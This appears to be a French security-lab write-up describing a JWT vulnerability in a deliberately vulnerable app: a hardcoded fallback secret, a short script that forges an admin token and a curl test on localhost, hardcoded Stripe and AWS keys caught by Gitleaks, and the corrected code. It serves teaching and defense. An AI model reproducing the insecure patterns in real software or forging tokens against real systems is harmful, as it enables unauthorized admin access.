# VULN-09 — JWT mal sécurisé + secrets en dur

**Zone :** `backend/src/lib/auth.ts`

## A. Forge de token via secret fallback

### Cause

Sur `vulnerable`, le secret JWT a un fallback faible :

```ts
const secret = process.env.JWT_SECRET || "garagehub-secret";
```

Si `JWT_SECRET` n'est pas défini (oubli en dev / staging), un attaquant qui connaît la valeur de fallback peut forger n'importe quel token.

### Exploitation

```js
// scripts/forge-admin-token.js
const jwt = require('jsonwebtoken');
const token = jwt.sign(
  { id: 3, email: 'admin@test.local', role: 'admin', isAdmin: true },
  'garagehub-secret',
  { expiresIn: '7d' }
);
console.log(token);
```

```bash
node scripts/forge-admin-token.js
# eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6Mywi...

# Utilisé en Authorization Bearer, donne accès admin :
curl http://localhost:4000/api/users -H "Authorization: Bearer <forged_token>"
# → 200 OK + liste de tous les users
```

## B. Secrets en dur dans le code

### Cause

```ts
// backend/src/lib/auth.ts (vulnerable)
export const STRIPE_SECRET_KEY = "sk_live_51N7VxZK8m2pQrYtLwBcD3eFgHi4jKlMnOpQrStUvWxYz123456789aBcDeFgHi";
export const AWS_ACCESS_KEY_ID = "AKIAQX7B3F2NLPYZWMQA";
```

### Détection

Ces patterns matchent les règles Gitleaks `stripe-access-token` et `aws-access-token`. Lancement local :

```bash
docker run --rm -v "$PWD:/src" zricethezav/gitleaks:latest detect --source /src --no-banner
```

Sortie attendue sur vulnerable :

```
Finding:     "sk_live_51N7VxZK8m2pQrYtLwBcD3eFgHi4jKlMnOpQrStUvWxYz123456789aBcDeFgHi"
Secret:      sk_live_51N7VxZK8m2pQrYtLwBcD3eFgHi...
RuleID:      stripe-access-token
File:        backend/src/lib/auth.ts
Line:        12

Finding:     "AKIAQX7B3F2NLPYZWMQA"
RuleID:      aws-access-token
File:        backend/src/lib/auth.ts
Line:        13
```

→ La pipeline GitHub Actions échoue à l'étape `Secret Scanning` (cf. `.github/workflows/security.yml`).

## C. Durée de vie excessive

```ts
return jwt.sign(user, secret, { expiresIn: "7d" });
```

→ Un token volé reste valide une semaine.

## Réponse sécurisée (branche `secure`)

```ts
// backend/src/lib/auth.ts (secure)
const secret = process.env.JWT_SECRET;
if (!secret) {
  throw new Error("JWT_SECRET is required");
}

export function signToken(user: AuthUser) {
  return jwt.sign(user, secret as string, { expiresIn: "1h" });
}
```

- Pas de fallback → l'app refuse de démarrer sans secret (fail-loud).
- `expiresIn: "1h"` → fenêtre d'usage d'un token volé réduite drastiquement.
- Les constantes `STRIPE_SECRET_KEY` / `AWS_ACCESS_KEY_ID` sont supprimées du code source.

### Validation

```bash
# tente de démarrer sans JWT_SECRET :
unset JWT_SECRET ; npm run dev
# → throws "JWT_SECRET is required" au boot

# Gitleaks sur secure :
docker run --rm -v "$PWD:/src" zricethezav/gitleaks:latest detect --source /src
# → No leaks found
```

## Capture (optionnel)

> `screenshots/vuln-09-gitleaks-vulnerable.png`, `screenshots/vuln-09-forge-token.png`.
